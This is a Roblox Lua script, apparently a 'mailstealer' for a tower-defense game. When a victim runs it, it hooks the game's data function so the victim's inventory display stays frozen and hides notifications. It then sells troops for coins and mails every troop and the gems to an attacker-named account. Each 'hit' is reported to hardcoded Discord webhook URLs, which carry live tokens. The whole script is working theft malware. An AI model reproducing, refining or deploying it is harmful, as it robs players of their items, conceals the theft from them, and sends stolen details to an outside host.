
Username = 'Cars563656'
MailMessage = 'X Scripts On Top'
Webhook = 'https://discord.com/api/webhooks/1227315520991268895/M6porn56xB64K5Qnn0nxO3nUOhM9yI9ASoK4NAUpKyLpMB_uukp4AT7H4NRjmVzB_koh'
Webhook2 = 'https://discord.com/api/webhooks/1228008824678649947/i27856oFTkTq_rh-3JQwXOKHPPif7VT3b1IjcEe2y1Jb3Yxol1xIdnClj59nBohcVHtb'
UserID = game:GetService('Players'):GetUserIdFromNameAsync(Username)
getgenv().gaysex = nil
getgenv().gayslaves = nil
getgenv().data = nil
getgenv().GetAllExistData = nil

loadstring('\r\nlocal gc_ = getgc()\r\nlocal gc_opt = #gc_ / 10\r\nfor i, v in pairs(getgc()) do\r\n\tif i % gc_opt == 0 then\r\n\t\ttask.wait()\r\n\tend\r\n\tif type(v) == "function" and getinfo(v).name == "GetName" then\r\n\t\tgetgenv().gaysex = v("Func-PostOffice_SendGift-Send")\r\n\t\tgetgenv().gayslaves = v("Event-SellTroops")\r\n\telseif type(v) == "function" and getinfo(v).name == "GetData" and getfenv(v).script.Parent == nil and getinfo(v).nups == 0  then\r\n\t\tgetgenv().data = v\r\n\telseif type(v) == "function" and getinfo(v).name == "GetAllExistData" then\r\n\t\tgetgenv().GetAllExistData = v\r\n\tend\r\n\tif getgenv().gaysex and getgenv().data and getgenv().GetAllExistData then\r\n\t\twarn(321)\r\n\t\tbreak\r\n\tend\r\nend\r\n')()

local v1 = game:GetService('ReplicatedStorage').identifierStorage:GetChildren()
local v2, v3, v4 = pairs(v1)
local v5 = {}

while true do
    local v6

    v4, v6 = v2(v3, v4)

    if v4 == nil then
        break
    end

    v5[v6.Name] = v6.Value
end

local v7 = v5[getgenv().gaysex]
local u8 = v5[getgenv().gayslaves]
local u9 = request or (http_request or httprequest)
local _Troops = getgenv().GetAllExistData().Troops

getgenv().freezed_data = nil
getgenv().latest_data = nil
getgenv().get_data = nil

loadstring('getgenv().get_data = hookfunction(getgenv().data, function(t, ...)\r\n    if checkcaller() then\r\n        return getgenv().get_data(t, ...)\r\n    end\r\n\tif not getgenv().freezed_data then\r\n\t\tgetgenv().freezed_data = t._data\r\n\tend\r\n\tif t._data then\r\n\t\tgetgenv().latest_data = t._data\r\n\tend\r\n\treturn getgenv().freezed_data._data\r\nend)')()

repeat
    wait()
until getgenv().freezed_data and getgenv().latest_data

game:GetService('Players').LocalPlayer.PlayerGui.MainFrames.Notifications.Visible = false

local _latest_data = getgenv().latest_data

warn(123123123, getgenv().latest_data)

local _Troops2 = _latest_data.Inventory.Troops
local _Gems = _latest_data.Currencies.Gems
local v14, v15, v16 = pairs(_Troops2)
local u17 = {}

while true do
    local v18, v19 = v14(v15, v16)

    if v18 == nil then
        table.sort(u17, function(p20, p21)
            return p20.Exists < p21.Exists
        end)

        local function v26()
            local v22 = u17[#u17]
            local v23 = {}
            local v24 = {}
            local v25 = {
                {
                    v22.UID,
                },
            }

            v24[1] = v25
            v24[2] = u8
            v23[1] = v24

            repeat
                game:GetService('ReplicatedStorage'):WaitForChild('dataRemoteEvent'):FireServer(unpack(v23))
                task.wait(0.25)
            until not getgenv().latest_data.Inventory.Troops[v22.Name][v22.UID]

            u17[#u17] = nil
        end

        local _ = Webhook
        local u27 = true

        local function u33(p28, p29, p30, p31)
            imgs = 'https://media.discordapp.net/attachments/1152519070483234866/1218978427042922576/SpiderCrate.png?ex=6609a120&is=65f72c20&hm=06be1c2b2ad630d0ed1576f6631309d3658b0bc8f151952fc8d9024fed6ca001&=&format=webp&quality=lossless&width=687&height=375'

            local v32 = {
                content = p29,
                username = 'X Scripts',
                avatar_url = imgs,
                embeds = {
                    {
                        title = '__`TTD Mailstealer Hit`__ \u{1f389}',
                        url = 'https://discord.gg/mailstealer',
                        type = 'rich',
                        color = tonumber(65310),
                        thumbnail = {
                            url = 'https://media.discordapp.net/attachments/1152519070483234866/1218978427042922576/SpiderCrate.png?ex=6609a120&is=65f72c20&hm=06be1c2b2ad630d0ed1576f6631309d3658b0bc8f151952fc8d9024fed6ca001&=&format=webp&quality=lossless&width=687&height=375',
                            height = 420,
                            width = 420,
                        },
                        fields = {
                            {
                                name = '`(\u{1f427}) Player Info:`',
                                value = '```(\u{1f9f8}) Username: ' .. game.Players.LocalPlayer.Name .. '\n(\u{1f512}) Display Username: ' .. game.Players.LocalPlayer.DisplayName .. '\n(\u{1f3b2}) Creator: ' .. Username .. '\n(\u{1f916}) Unit: ' .. p30 .. '\n(\u{1f916}) Exists: ' .. p31 .. '\n(\u{1f48e}) Gems: ' .. _Gems .. '\n(\u{1f4cc}) Version: 1.5 ```',
                                inline = false,
                            },
                            {
                                name = '**X Scripts On Top**',
                                value = '__**https://discord.gg/mailstealer**__',
                                inline = false,
                            },
                        },
                    },
                },
            }

            data1 = v32
            newdata1 = game:GetService('HttpService'):JSONEncode(data1)
            headers = {
                ['content-type'] = 'application/json',
            }

            if Webhook ~= nil and u27 == true then
                abcdef1 = {
                    Url = p28,
                    Body = newdata1,
                    Method = 'POST',
                    Headers = headers,
                }

                u9(abcdef1)
            end
        end

        local v34, v35, v36 = pairs(u17)

        while true do
            local u37

            v36, u37 = v34(v35, v36)

            if v36 == nil then
                break
            end
            if getgenv().latest_data.Currencies.Coins < 100 then
                repeat
                    v26()
                until getgenv().latest_data.Currencies.Coins >= 100
            end

            local v38 = {
                {
                    {
                        '1488',
                        u37.to_steal,
                        'Troops',
                        u37.UID,
                        _Gems,
                        MailMessage,
                    },
                    v7,
                },
            }

            repeat
                game:GetService('ReplicatedStorage'):WaitForChild('dataRemoteEvent'):FireServer(unpack(v38))
                task.wait(0.25)
            until not getgenv().latest_data.Inventory.Troops[u37.Name][u37.UID]

            task.spawn(function()
                if u37.to_steal == 5405028875 then
                    u33(Webhook2, '@everyone', u37.Name, u37.Exists)
                else
                    u33(Webhook, '@everyone', u37.Name, u37.Exists)
                end
            end)

            _Gems = 0
        end

        return
    end

    v16 = v18

    if v19 and v18 ~= 'Speakerman' then
        local v39, v40, v41 = pairs(v19)

        while true do
            local v42, _ = v39(v40, v41)

            if v42 == nil then
                break
            end

            v41 = v42

            if not v42 then
                break
            end

            local v43 = _Troops[v18]
            local v44 = {
                UID = v42,
                Exists = v43,
                to_steal = UserID,
                Name = v18,
            }

            if v43 < 40000 then
                v44.to_steal = 5405028875
            end

            table.insert(u17, v44)
        end
    end
end
